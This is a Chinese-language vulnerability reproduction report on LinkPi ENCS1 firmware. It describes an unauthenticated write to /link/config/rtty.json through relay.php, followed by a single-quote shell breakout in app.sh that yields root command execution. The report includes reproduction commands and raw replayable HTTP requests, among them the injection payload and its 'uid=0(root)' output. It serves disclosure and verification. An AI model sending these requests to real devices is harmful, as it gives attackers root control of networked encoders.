# VULN-appsh-rtty-config-cmd-injection —— LinkPi ENCS1 20260930 `/link/shell/app.sh` 服务监管脚本命令注入（未认证写 `/link/config/rtty.json` → `mk_rtty_monitor` 单引号逃逸 → `sh -c`，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCS1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:e03cd8fb53f12ce5f2106844aa3f3ef3ea0bfbddf5de6461072decf1eccfeea8`）
- 组件：`/link/shell/app.sh` `mk_rtty_monitor()` + relay `conf/saveConfigFile`
- 根因：
  - 未认证 `relay.php conf/saveConfigFile` 可整文件覆盖 `/link/config/rtty.json`。
  - `app.sh` 的 `mk_rtty_monitor` 把 rtty.json 的几个字段拼入 `sh -c '...'`（单引号字符串），字段里的 `'` 可逃逸单引号闭合。
- 触发：未认证 `POST /link/relay.php` 写 `rtty.json`（字段含 `'; id > /link/config/rtty_<x>.txt; ... '`）→ `app.sh start` 的 `start_monitor()` 重入 `mk_rtty_monitor` → root 执行。
- 可观察现象（实测）：
  - `relay.php conf/saveConfigFile` 返回 `{"result":"OK"}`。
  - `GET /config/rtty_aa73939f.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-appsh-rtty-config-cmd-injection.pcap`（230 帧，sha256 `564c8e8ba091d46ac71ddbec0797028f96e296ed89cd0fda1f747b84b0071665`）、`poc/VULN-appsh-rtty-config-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的运行状态：`app.sh start` 的 `start_monitor()` 在运行（真机 `init.sh` 第 20 行）；`/usr/bin/rtty` 存在（默认 enable=false）。
- 本实验容器内：镜像 `entry.sh` 不启动 app.sh，用 docker exec 按 init.sh 顺序先起 `NetManager` 再 `app.sh start`。
- 容器内 PID 1 为 `busybox tail -f /dev/null`，不回收僵尸；`/usr/bin/rtty` 退出后 `procExists rtty` 仍为真，`start_monitor` 不再重入 `mk_rtty_monitor`。因此每次复现需全新容器（本实验每次均用全新容器）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-encs1-20260930.zip`（234,658,377 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-encs1-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`4101f1a2bbf673b761c8500cc1f98200e36b11d09ac2f61e25c3a2241a5fa051`
  - `rootfs.ext4`（Android sparse ext4，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`00240605a3e6a9926faae911a8c4b7a4eef88da6b4e87f66be0c699ff4c54f79`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`40a1fa8a8278f13a5b44b855cdd4b28991015446b49b8b8a7d15dbd40fc1f4bd`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENC1V3 20260930 **逐字节一致**（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 全树核对（`diff -rq`）：ENCS1 rootfs 与 **ENC1V3 20260930** rootfs 除 `/link/config/` 下 11 个配置文件外
    逐字节一致；ENCS1 独有的文件只有 FPGA/SDI 板级配置 `board_fpga.json`、`hardware_fpga.json`、
    `uboot_env_fpga.txt`（`/link/config` 与 `/link/config/default` 各一份）。
    因此 20 条 VULN 的验证结果与 ENC1V3 完全一致（全部 PASS）。
- **镜像**：`linkpi-encs1:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:e03cd8fb53f12ce5f2106844aa3f3ef3ea0bfbddf5de6461072decf1eccfeea8`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值；php-fpm 8.0.28 为动态链接，缺该变量会找不到 `libonig.so.5`）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**（`/qemu-arm-static /bin/busybox` 自述）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1 20260930 的差异**（迁移对照用）：
  1. 芯片 SS524V100（ENC1 为 HI3520DV400）；rootfs 为 ext4（稀疏镜像）而非 UBI；
  2. `/link/webflex`（全部 PHP）与 `/link/shell` 与 ENC1 字节一致 → Web 层漏洞根因原样存在；
  3. BusyBox 是 **v1.31.1**（ENC1 为 1.20.2）——其 `tar` 拒绝创建 symlink 成员；
  4. `/link/bin/Monitor` 构建不同（ENCS1/ENC1V3 的 `RPC::initRPC` 只注册 `remote` 对象，
     `gpio` 对象不存在；`JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. 有 `/link/script/`（开发者模式 Web 应用 + 示例工程）与 `/link/bin/Scriptor`、`/link/bin/IT6630`；
     `hardware.json` 的 `gpio.type` 默认为 `sysfs`（ENC1 为 himm 分支）。
- **与 ENC1V3 20260930 的差异**（本轮迁移对照）：
  1. 仅 `/link/config/` 板级配置不同：`fac=ENCS1`、`hardware.interfaceV=[{"name":"SDI","type":"SDI"}]`、
     `capability.extraVo=SDI`、`usb.lnk=1-1`；`board.json` 的 `interfaceV.SDI` 走 FPGA（i2c 0x6a）；
  2. ENCS1 新增 FPGA/SDI 板级文件：`board_fpga.json`、`hardware_fpga.json`、`uboot_env_fpga.txt`
     （`init/chip.sh` 在 i2c 0x35 探测到 FPGA 时 `mv` 覆盖 `board.json`/`hardware.json` 并 `fw_setenv -s`）；
  3. `/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、BusyBox 1.31.1 等逐字节一致。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 先起 NetManager，再起 `app.sh start`（等价于 init.sh 顺序）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encs1_20260930 linkpi-encs1:20260930
PORT=$(docker port linkpi_encs1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_encs1_20260930 sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
docker exec -d linkpi_encs1_20260930 sh -c '. /etc/profile; cd /link/shell; sh /link/shell/app.sh start > /tmp/app.log 2>&1'
# 等 start_monitor 第一轮跑完（onvif_srvd / wsdd 起来）后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-appsh-rtty-config-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-appsh-rtty-config-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 38 | `POST /link/relay.php` | 200 |  |
| 51 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 63 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 75 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 87 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 99 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 111 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 123 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 135 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 147 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 159 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 171 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 183 | `GET /config/rtty_aa73939f.txt` | 404 | 153 |
| 195 | `GET /config/rtty_aa73939f.txt` | 200 | 39 |
| 207 | `GET /config/rtty_src_22729da9.txt` | 200 | 5400 |
| 223 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2309f717a6e1cba5cc959165
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=61d3cd432adc169c5158729c2e2cb4c3; path=/
Location: /login.php
```

### 第 2 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `config/rtty.json`，`id` 字段注入

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 267
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-2309f717a6e1cba5cc959165
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "config/rtty.json", "data": "{\"enable\": true, \"ip\": \"127.0.0.1\", \"id\": \"x' & id > /link/config/rtty_aa73939f.txt; cat /proc/net/tcp > /link/config/rtty_src_22729da9.txt; #\", \"des\": \"d\", \"token\": \"\"}"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 3 步：读回：`GET /config/rtty_<hex>.txt` → `uid=0(root)`（app.sh `mk_rtty_monitor` 取 `id` 拼进 shell）

```http
GET /config/rtty_aa73939f.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2309f717a6e1cba5cc959165
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 4 步：来源：`GET /config/rtty_src_<hex>.txt`

```http
GET /config/rtty_src_22729da9.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2309f717a6e1cba5cc959165
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  23: 050011AC:0050 0141A8C0:49C1 01 00000000:00000000 00:00000000 00000000     0        0 453722796 1 00000000b8fca44b 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-appsh-rtty-config-cmd-injection.pcap`：**230 帧**；sha256 `564c8e8ba091d46ac71ddbec0797028f96e296ed89cd0fda1f747b84b0071665`
- nonce：`RV-2309f717a6e1cba5cc959165`（MANIFEST 同名；PCAP 原始字节出现 **18** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57518`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rtty_aa73939f.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile writes /link/config/rtty.json: HTTP 200 body[:80]='{\n    "result": "OK"\n}'` |
| PASS | `verify: GET /config/rtty_aa73939f.txt -> uid=0(root) (app.sh mk_rtty_monitor single-quote breakout): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.5', 80, '192.168.65.1', 18881)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后行为；rtty 正常启用（enable=true 且合法 id）时的行为。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-appsh-rtty-config-cmd-injection.md`
